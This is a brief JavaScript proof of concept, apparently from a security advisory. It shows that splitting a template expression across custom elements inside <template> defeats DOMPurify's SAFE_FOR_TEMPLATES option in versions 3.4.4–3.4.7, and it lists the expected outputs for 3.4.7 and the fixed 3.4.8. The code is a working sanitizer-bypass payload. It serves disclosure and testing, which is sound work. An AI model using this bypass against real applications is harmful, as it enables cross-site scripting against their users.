// Minimal vulnerable code snippet (DOMPurify 3.4.4 - 3.4.7, npm package "dompurify").
// Run in Node with jsdom:  npm i dompurify@3.4.7 jsdom@26
//
// The careless application sanitizes attacker HTML with SAFE_FOR_TEMPLATES and a
// DOM output mode, then hands the DOM to something that evaluates template content.

const { JSDOM } = require('jsdom');
const createDOMPurify = require('dompurify');

const window = new JSDOM('<!DOCTYPE html><html><body></body></html>').window;
const DOMPurify = createDOMPurify(window);

// Attacker input: "${alert(document.domain)}" split across two custom elements
// inside <template>. The custom elements are removed (KEEP_CONTENT default true)
// and their text children become two adjacent text nodes: "$" and "{...}".
const dirty =
  '<p>x</p>' + // forces the template into <body> for DOMParser
  '<template>' +
    '<x-split-1>$</x-split-1>' +
    '<x-split-2>{alert(document.domain)}</x-split-2>' +
  '</template>';

const clean = DOMPurify.sanitize(dirty, {
  RETURN_DOM: true,
  SAFE_FOR_TEMPLATES: true,
});

const tmpl = clean.querySelector('template');
tmpl.content.normalize(); // template engines routinely normalize before reading
console.log(tmpl.content.textContent);
// 3.4.7 -> "${alert(document.domain)}"   (bypass: expression survived)
// 3.4.8 -> " "                           (scrubbed)
